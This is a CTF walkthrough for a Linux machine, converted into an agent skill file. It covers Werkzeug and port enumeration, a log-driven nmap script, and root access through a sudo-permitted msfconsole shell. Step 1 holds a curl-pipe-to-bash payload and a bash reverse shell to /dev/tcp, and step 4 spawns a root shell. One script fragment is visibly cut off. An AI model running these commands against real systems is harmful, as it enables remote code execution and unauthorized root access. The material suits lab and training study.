---
id: challenge-walkthrough-e45c42
name: Walkthrough (fc2abc)
description: 1, enumerate ports and web-contents 22/tcp ssh 5000/tcp http Werkzeug httpd 0.16.1 (Python 3.8.5) To be honest, I think this version of Werkzeug must have some exploits Werkzeug - 'Debug Shell' Command Execution https://github.com/its-arun/Werkzeug-Debug-RCE.git From the index page, we can know this is a nmap and metasploit usage website. So let's check the command injections: Given that all three of these seem to be running binaries from a Linux system, I’ll try command injection in each input, but without luck. Any non-alphanumeric characters in the searchsploit box lead to this warning stop
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [nmap, curl, netcat, python, file, git]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-372a5c9a11d2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-372a5c9a11d2.json` (`TECH-6F61EFBE9D9C77AA`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: # Change me payload = 'curl {target_ip}/shell.sh|bash' # make the shell.sh #!/bin/bash bash -i >& /dev/tcp/{target_ip}/1337 0>&1

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: #!/bin/bash log=/home/kid/logs/hackers cd /home/pwn/ cat $log | cut -d' ' -f3- | sort -u | while read ip; do sh -c "nmap --top-ports 10 -oN recon/${ip}.nmap ${ip} 2>&1 >/dev/null" & done if [[ $(wc -l $log; fi Reviewing the script, it is setting the log variable to /home/kid/logs/hackers. Next, it is changing the directory to the /home/pwn directory. After changing the directory, it uses cat to read the log file. Next, it uses space as a delimiter on the third field. It then passes the results to a while loop as an IP address and uses nmap to scan the IP.

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: Matching Defaults entries for pwn on scriptkiddie: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin User pwn may run the following commands on scriptkiddie: (root) NOPASSWD: /opt/metasploit-framework-6.0.9/msfconsole

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
irb
system("/bin/bash")

Then we can run /bin/bash as root
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
